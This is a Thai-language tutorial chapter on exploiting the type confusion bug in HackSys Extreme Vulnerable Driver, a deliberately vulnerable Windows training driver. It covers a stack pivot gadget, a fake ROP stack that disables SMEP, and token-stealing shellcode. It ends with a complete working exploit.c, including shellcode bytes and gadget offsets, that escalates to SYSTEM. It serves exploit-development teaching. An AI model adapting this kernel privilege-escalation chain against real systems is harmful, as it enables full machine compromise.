---
title: "HEVD: Type Confusion และ Stack Pivot"
order: 30
draft: true
description: คุมได้แค่ function pointer ตัวเดียว ไม่ได้คุม stack เลย แล้วจะ ROP ยังไง ?
credit:
  title: HackSys Extreme Vulnerable Driver
  url: https://github.com/hacksysteam/HackSysExtremeVulnerableDriver
  author: HackSys Team
cover: /images/pwnbook/windows/kernel-stack-based/hevd-type-confusion/cover.png
downloads:
  - name: win-hevd-type-confusion.zip
    url: /downloads/pwnbook/windows/win-hevd-type-confusion.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

> โจทย์ในบทนี้มาจาก [HackSys Extreme Vulnerable Driver (HEVD)](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver) ของ [HackSys Team](https://hacksys.io/) ครับ

# บทนำ

2 บทที่ผ่านมาในฝั่ง Stack เราเขียนทับ stack ของ `Kernel` ได้ยาว ๆ เลยวาง `ROP` chain ลงไปได้สบาย

แต่บัคส่วนใหญ่ในโลกจริงไม่ได้ใจดีขนาดนั้นครับ หลายตัวให้เราแค่ **คุม function pointer ได้ตัวเดียว** (`UAF`, `Type Confusion` ...) คือเราเลือกได้ว่า `Kernel` จะ `call` ไปที่ไหน 1 ครั้ง แล้วจบ stack ยังเป็นของ `Kernel` เหมือนเดิม เราไม่ได้เขียนอะไรลงไปเลย

> 🤔 "ก็ชี้ไปที่ shellcode เลยสิ ?"

`SMEP` ครับ 555 จอฟ้า `0xFC` เหมือนบทแรก

> 🤔 "งั้นก็ ROP ปิด SMEP ก่อน ?"

`ROP` ต้องมี chain อยู่บน stack แต่เราไม่ได้คุม stack ...

ทางออกคือ ถ้าเราเอาของไปวางบน stack ของ `Kernel` ไม่ได้ ก็ **ย้าย stack มาหาของเรา** แทนครับ ท่านี้เรียกว่า **`Stack Pivot`**

> [!NOTE]
> Lab ใช้ตัวเดิมได้เลยครับ

----
# ช่องโหว่

source อยู่ในไฟล์ [TypeConfusion.c](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver/blob/master/Driver/HEVD/Windows/TypeConfusion.c) และ มันคือ `Type Confusion` แบบเดียวกับ [บทฝั่ง User](/pwnbook/windows/heap-based/type-confusion/) เลย

```c title="TypeConfusion.h / TypeConfusion.c (ตัดมาบางส่วน)" {4,12,13,20,21,24,29}
typedef struct _USER_TYPE_CONFUSION_OBJECT
{
    ULONG_PTR ObjectID;
    ULONG_PTR ObjectType;                       // ของเรา: ตัวเลข
} USER_TYPE_CONFUSION_OBJECT;

typedef struct _KERNEL_TYPE_CONFUSION_OBJECT
{
    ULONG_PTR ObjectID;
    union
    {
        ULONG_PTR ObjectType;                   // [1] ช่องเดียวกัน
        FunctionPointer Callback;               //     เป็นได้ทั้งตัวเลข และ function pointer
    };
} KERNEL_TYPE_CONFUSION_OBJECT;

NTSTATUS TriggerTypeConfusion(_In_ PUSER_TYPE_CONFUSION_OBJECT UserTypeConfusionObject)
{
    ...
    KernelTypeConfusionObject->ObjectID = UserTypeConfusionObject->ObjectID;
    KernelTypeConfusionObject->ObjectType = UserTypeConfusionObject->ObjectType;    // [2]

    // version ที่ปลอดภัยจะมีบรรทัดนี้: KernelTypeConfusionObject->Callback = &TypeConfusionObjectCallback;
    Status = TypeConfusionObjectInitializer(KernelTypeConfusionObject);
}

NTSTATUS TypeConfusionObjectInitializer(_In_ PKERNEL_TYPE_CONFUSION_OBJECT KernelTypeConfusionObject)
{
    KernelTypeConfusionObject->Callback();                                           // [3]
}
```

- `[1]` `ObjectType` กับ `Callback` อยู่ใน `union` เดียวกัน คือใช้ memory ช่องเดียวกัน
- `[2]` `Driver` copy `ObjectType` ที่เราส่งมาลงไป
- `[3]` แล้วก็เรียกช่องนั้นในฐานะ `Callback` โดยที่ไม่มีใครตั้งค่า `Callback` ตัวจริงให้เลย

| offset | เราเขียนในฐานะ | Kernel อ่านในฐานะ |
|:---|:---|:---|
| `+0x00` | `ObjectID` | `ObjectID` |
| **`+0x08`** | **`ObjectType`** (ตัวเลข 8 bytes อะไรก็ได้) | **`Callback`** (address ที่จะ `call`) |

| | ค่า |
|:---|:---|
| `IOCTL` code | `0x222023` |

เพราะฉะนั้นแล้วเราใส่ `ObjectType` เป็นอะไร `Kernel` ก็ `call` ไปที่นั่นครับ

![windbg](/images/pwnbook/windows/kernel-stack-based/hevd-type-confusion/tc-windbg.png "จุดที่ Kernel เรียก Callback และ gadget ที่เราจะใช้")

`call qword ptr [rbx+8]` นั่นคือทั้งหมดที่เราได้ **`call` 1 ครั้ง ไปที่ไหนก็ได้** แต่ไม่ได้คุม argument ไม่ได้คุม stack

# Stack Pivot

เราต้องการ gadget ที่ **เปลี่ยนค่า `rsp`** ไปเป็น address ที่เราคุมได้ครับ และ ที่ที่เราคุมได้แน่ ๆ ก็คือ memory ของ Process เราเอง

หาใน `ntoskrnl.exe` แล้วเจอตัวนี้

| Gadget | offset จาก `nt` |
|:---|:---|
| `mov esp, 0x440f41c1 ; ret` | `0x2ccaf0` |

`mov esp, ...` บน x64 จะล้าง 32 bits บนของ `rsp` เป็น `0` ให้ด้วย เพราะฉะนั้นแล้วหลัง gadget นี้ `rsp` = `0x00000000440f41c1` ซึ่งเป็น address ฝั่ง User และ เรา `VirtualAlloc` memory ตรงนั้นรอไว้ได้

> [!NOTE]
> gadget นี้ไม่ได้เป็น instruction จริงของ `Kernel` นะครับ มันคือ bytes `bc c1 41 0f 44 c3` ที่บังเอิญอยู่กลาง instruction อื่น (`MiObtainDynamicVa+0x770`) เหมือน gadget ที่เราหาในฝั่ง User \
> ค่า `0x440f41c1` เราเลือกเองไม่ได้ และ มันไม่ได้หาร 8 ลงตัวด้วย แต่ `pop` กับ `ret` ทำงานกับ stack ที่ไม่ align ได้ปกติครับ

```flow title="เกิดอะไรขึ้นหลัง call"
HEVD | `call [rbx+8]` | ไปที่ gadget ของเรา
! nt | `mov esp, 0x440f41c1` | `rsp` ย้ายมาอยู่ใน memory ของเรา
! nt | `ret` | `pop` address ถัดไปจาก **stack ปลอม**
* stack ปลอม | `pop rcx ; ret` → `mov cr4, rcx ; ret` | chain ปิด `SMEP` ตัวเดิม
+ stack ปลอม | shellcode | `Token Stealing`
```

```stack title="Stack ปลอมที่ 0x440f41c1 (อยู่ใน Process ของเรา)"
! 0x440f41c1 | pop rcx ; ret | ← `rsp` หลัง pivot
0x440f41c9 | 0x2506f8 | `CR4` ที่ปิด `SMEP`
! 0x440f41d1 | mov cr4, rcx ; ret |
+ 0x440f41d9 | address ของ shellcode |
```

> [!WARNING]
> memory ที่ใช้เป็น stack ปลอมต้อง `VirtualLock` ไว้ด้วยครับ ถ้ามันโดน page out ไปอยู่ใน disk แล้ว `Kernel` มาใช้เป็น stack จะจอฟ้าทันที

# กลับบ้านยังไง

ปัญหาใหม่ของบทนี้ครับ ในบท Stack Buffer Overflow `rsp` ยังอยู่บน stack ของ `Kernel` ตลอด เราแค่ `add rsp, 0x10` ก็กลับได้ แต่รอบนี้ **`rsp` เดิมหายไปแล้ว** โดน `mov esp` เขียนทับไปตั้งแต่ gadget แรก ไม่มี register ไหนจำค่าเดิมไว้ให้เลย

ข่าวดีคือเรารู้ว่ามันควรจะชี้ไปที่ไหนครับ ตอนที่ `HEVD` สั่ง `call [rbx+8]` CPU `push` `Return Address` ลง stack ของ `Kernel` ไว้ ซึ่งก็คือ instruction ถัดจาก `call` (`HEVD + 0x8754e` ตามรูปด้านบน) ถ้าเราหาช่องนั้นเจอ แล้วตั้ง `rsp` ให้ชี้ไปที่มัน จากนั้น `ret` ทุกอย่างก็จะเหมือน `Callback` return กลับไปตามปกติ

แล้วจะหาเจอได้ยังไง ? `_KTHREAD` ของเรามี field `InitialStack` (`+0x28`) ที่บอกว่า stack ของ thread นี้เริ่มต้นที่ไหน เราก็ **ไล่จากตรงนั้นลงมาทีละ 8 bytes จนเจอค่า `HEVD + 0x8754e`**

```nasm title="shellcode.s (ครึ่งหลัง)"
    mov rdx, [rdx+0x28]             ; _KTHREAD.InitialStack (บนสุดของ stack)
    movabs rcx, <HEVD + 0x8754e>    ; Return Address ที่เรากำลังหา
scan:
    sub rdx, 8
    cmp [rdx], rcx
    jne scan
    mov rsp, rdx                    ; rsp กลับมาอยู่บน stack ของ Kernel

    movabs rcx, 0x3506f8            ; CR4 เดิม
    movabs rdx, <mov cr4, rcx ; ret>
    jmp rdx                         ; เปิด SMEP แล้ว ret กลับเข้า HEVD
```

ส่วน register อื่นไม่ต้องซ่อมเลยครับ เพราะรอบนี้เราไม่ได้ overflow อะไร register ที่ต้องรักษาค่า (`rbx`, `rsi`, `rdi`, `r12` - `r15`) ไม่มีตัวไหนโดนแตะ shellcode ใช้แค่ `rax`, `rcx`, `rdx`, `r8` ซึ่งเป็น register ที่ function ไหนก็เปลี่ยนค่าได้อยู่แล้ว

> [!TIP]
> base ของ `HEVD.sys` หาได้จาก `EnumDeviceDrivers` เหมือน `nt` เลยครับ แค่ต้องไล่เทียบชื่อด้วย `GetDeviceDriverBaseName`

# Exploit

```c title="exploit.c"
// exploit.c : HEVD Type Confusion + Stack Pivot (Windows Server 2022 build 20348)
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <psapi.h>

#define IOCTL_TYPE_CONFUSION 0x222023

#define PIVOT         0x2ccaf0          // mov esp, 0x440f41c1 ; ret
#define FAKE_STACK    0x440f41c1
#define POP_RCX_RET   0x21e64d          // pop rcx ; ret
#define MOV_CR4_RCX   0x3b0c37          // mov cr4, rcx ; ret
#define CR4_SMEP_OFF  0x2506f8
#define CR4_ORIGINAL  0x3506f8
#define HEVD_RETURN   0x8754e           // HEVD!TypeConfusionObjectInitializer+0x3a

typedef unsigned long long u64;

typedef struct {
    u64 ObjectID;
    u64 ObjectType;                     // ใน Kernel ช่องนี้คือ Callback
} USER_TYPE_CONFUSION_OBJECT;

unsigned char shellcode[] = {
    0x65, 0x48, 0x8b, 0x04, 0x25, 0x88, 0x01, 0x00, 0x00,   // mov rax, gs:[0x188]      ; _KTHREAD
    0x48, 0x89, 0xc2,                                       // mov rdx, rax
    0x48, 0x8b, 0x80, 0xb8, 0x00, 0x00, 0x00,               // mov rax, [rax+0xb8]      ; _EPROCESS ของเรา
    0x49, 0x89, 0xc0,                                       // mov r8, rax
    0x48, 0x8b, 0x80, 0x48, 0x04, 0x00, 0x00,               // mov rax, [rax+0x448]     ; ActiveProcessLinks
    0x48, 0x2d, 0x48, 0x04, 0x00, 0x00,                     // sub rax, 0x448
    0x48, 0x83, 0xb8, 0x40, 0x04, 0x00, 0x00, 0x04,         // cmp qword [rax+0x440], 4 ; PID 4 ?
    0x75, 0xe9,                                             // jne -> วนต่อ
    0x48, 0x8b, 0x88, 0xb8, 0x04, 0x00, 0x00,               // mov rcx, [rax+0x4b8]     ; Token ของ System
    0x80, 0xe1, 0xf0,                                       // and cl, 0xf0
    0x49, 0x89, 0x88, 0xb8, 0x04, 0x00, 0x00,               // mov [r8+0x4b8], rcx      ; ใส่ให้ Process เรา
    0x48, 0x8b, 0x52, 0x28,                                 // mov rdx, [rdx+0x28]      ; --- หา stack เดิม ---
    0x48, 0xb9, 0, 0, 0, 0, 0, 0, 0, 0,                     // mov rcx, <Return Address ใน HEVD>
    0x48, 0x83, 0xea, 0x08,                                 // sub rdx, 8
    0x48, 0x39, 0x0a,                                       // cmp [rdx], rcx
    0x75, 0xf7,                                             // jne -> ไล่ลงไปเรื่อย ๆ
    0x48, 0x89, 0xd4,                                       // mov rsp, rdx             ; กลับมาใช้ stack ของ Kernel
    0x48, 0xb9, 0, 0, 0, 0, 0, 0, 0, 0,                     // mov rcx, <CR4 เดิม>
    0x48, 0xba, 0, 0, 0, 0, 0, 0, 0, 0,                     // mov rdx, <mov cr4, rcx ; ret>
    0xff, 0xe2                                              // jmp rdx
};

u64 driver_base(const char *name) {
    LPVOID drivers[1024];
    DWORD  needed;
    char   base_name[260];
    EnumDeviceDrivers(drivers, sizeof(drivers), &needed);
    for (DWORD i = 0; i < needed / sizeof(LPVOID); i++) {
        GetDeviceDriverBaseNameA(drivers[i], base_name, sizeof(base_name));
        if (!_stricmp(base_name, name)) return (u64)drivers[i];
    }
    return 0;
}

int main(int argc, char **argv) {
    DWORD ret;

    u64 nt   = driver_base("ntoskrnl.exe");
    u64 hevd = driver_base("HEVD.sys");
    printf("[+] nt base    = %llx\n", nt);
    printf("[+] HEVD base  = %llx\n", hevd);

    // [1] shellcode
    char *sc = VirtualAlloc(NULL, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    *(u64 *)(shellcode + 0x44) = hevd + HEVD_RETURN;
    *(u64 *)(shellcode + 0x5a) = CR4_ORIGINAL;
    *(u64 *)(shellcode + 0x64) = nt + MOV_CR4_RCX;
    memcpy(sc, shellcode, sizeof(shellcode));

    // [2] stack ปลอม ตรง address ที่ gadget บังคับไว้
    char *page = VirtualAlloc((LPVOID)0x440f0000, 0x10000, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!page) { puts("[-] cannot map fake stack"); return 1; }
    memset(page, 0, 0x10000);
    VirtualLock(page, 0x10000);                             // ห้ามโดน page out
    printf("[+] fake stack = %x\n", FAKE_STACK);

    u64 *rop = (u64 *)FAKE_STACK;
    rop[0] = nt + POP_RCX_RET;
    rop[1] = CR4_SMEP_OFF;
    rop[2] = nt + MOV_CR4_RCX;
    rop[3] = (u64)sc;

    // [3] ObjectType ของเรา = Callback ของ Kernel
    USER_TYPE_CONFUSION_OBJECT obj;
    obj.ObjectID   = 0x1337;
    obj.ObjectType = nt + PIVOT;

    HANDLE h = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
                           GENERIC_READ | GENERIC_WRITE, 0, NULL,
                           OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) { puts("[-] open failed"); return 1; }

    puts("[+] sending object");
    DeviceIoControl(h, IOCTL_TYPE_CONFUSION, &obj, sizeof(obj), NULL, 0, &ret, NULL);

    puts("[+] back in user mode");
    system(argc > 1 ? argv[1] : "cmd.exe");
    return 0;
}
```

![system](/images/pwnbook/windows/kernel-stack-based/hevd-type-confusion/tc-system.png "call ครั้งเดียว ได้ SYSTEM")

`nt authority\system` ครับ ^^ ผมรันไป 7 รอบ ไม่จอฟ้าเลยสักรอบ

> [!CAUTION] ท่านี้ไม่ได้ปลอดภัย 100%
> ช่วงสั้น ๆ ที่ `rsp` ชี้อยู่ใน memory ของ User ถ้ามี interrupt เข้ามาพอดี `Kernel` จะพยายามใช้ stack ปลอมของเราจัดการ interrupt นั้น ซึ่งอาจจบที่จอฟ้าได้ครับ โอกาสน้อยมากเพราะช่วงนั้นมีแค่ไม่กี่ instruction แต่ไม่ใช่ศูนย์ exploit ของจริงเลยพยายามทำให้ช่วง pivot สั้นที่สุด หรือ เลี่ยงไปใช้ท่า data-only แบบบท [Arbitrary Write](/pwnbook/windows/kernel-data-only/hevd-arbitrary-write/) ถ้าทำได้

# สรุป

| | Stack Buffer Overflow | Type Confusion |
|:---|:---|:---|
| สิ่งที่คุมได้ | stack ทั้งก้อน | function pointer 1 ตัว |
| `ROP` chain อยู่ที่ | stack ของ `Kernel` | stack ปลอมใน memory ของเรา |
| gadget แรก | `pop rcx ; ret` | `mov esp, ... ; ret` (pivot) |
| หา `rsp` ตอนกลับ | `add rsp, 0x10` | ไล่หา `Return Address` จาก `InitialStack` |
| register ที่ต้องซ่อม | `r12`, `r15`, `rbx`, `rdi` | ไม่มี |

ท่า `Stack Pivot` นี้ใช้ได้กับทุกบัคที่จบด้วยการคุม function pointer ครับ ไม่ว่าจะเป็น `Use After Free`, `Uninitialized Variable` หรือ `Pool Overflow` ที่ไปทับ pointer ของ object ข้าง ๆ

ไฟล์ทั้งหมดอยู่ใน `win-hevd-type-confusion.zip` ด้านบนนะครับ

ประมาณนี้ครับ!
